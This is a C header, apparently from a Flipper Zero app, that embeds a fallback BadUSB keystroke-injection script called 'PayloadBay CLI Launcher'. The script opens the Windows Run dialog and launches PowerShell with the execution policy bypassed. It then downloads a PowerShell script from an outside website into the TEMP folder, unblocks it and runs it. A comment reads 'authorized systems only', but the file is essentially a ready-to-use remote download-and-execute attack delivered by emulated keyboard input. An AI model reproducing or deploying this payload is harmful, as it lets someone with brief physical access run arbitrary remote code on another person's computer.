#pragma once

/* ⬡ CK42X · ck42x.com
 * payload bay cli launcher: embedded fallback HID script when the SD payload file is missing
 * gold on black. sting once.
 */
/* SEE: fallback script used when /ext/ck42x-payloads/payloadbay-launcher.txt is missing on SD */
static const char PAYLOADBAY_CLI_LAUNCHER[] =
    "REM CK42X PayloadBay CLI Launcher v2\n"
    "REM AUTHORIZED SYSTEMS ONLY\n"
    "REM Injected from Flipper app menu item 1 PayloadBay CLI\n"
    "\n"
    "DEFAULT_DELAY 100\n"
    "DELAY 2000\n"
    "\n"
    "GUI r\n"
    "DELAY 600\n"
    "STRING powershell -NoProfile -ExecutionPolicy Bypass\n"
    "ENTER\n"
    "DELAY 1500\n"
    "STRING [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12\n"
    "ENTER\n"
    "STRING $f=Join-Path $env:TEMP 'payloadbay.ps1'\n"
    "ENTER\n"
    "STRING try { Invoke-WebRequest -Uri 'https://www.ck42x.com/downloads/payloadbay.ps1' -OutFile $f -UseBasicParsing; Unblock-File $f -ErrorAction SilentlyContinue; & $f } catch { Write-Host $_.Exception.Message -ForegroundColor Red; Read-Host 'PayloadBay error - Press Enter' }\n"
    "ENTER\n";
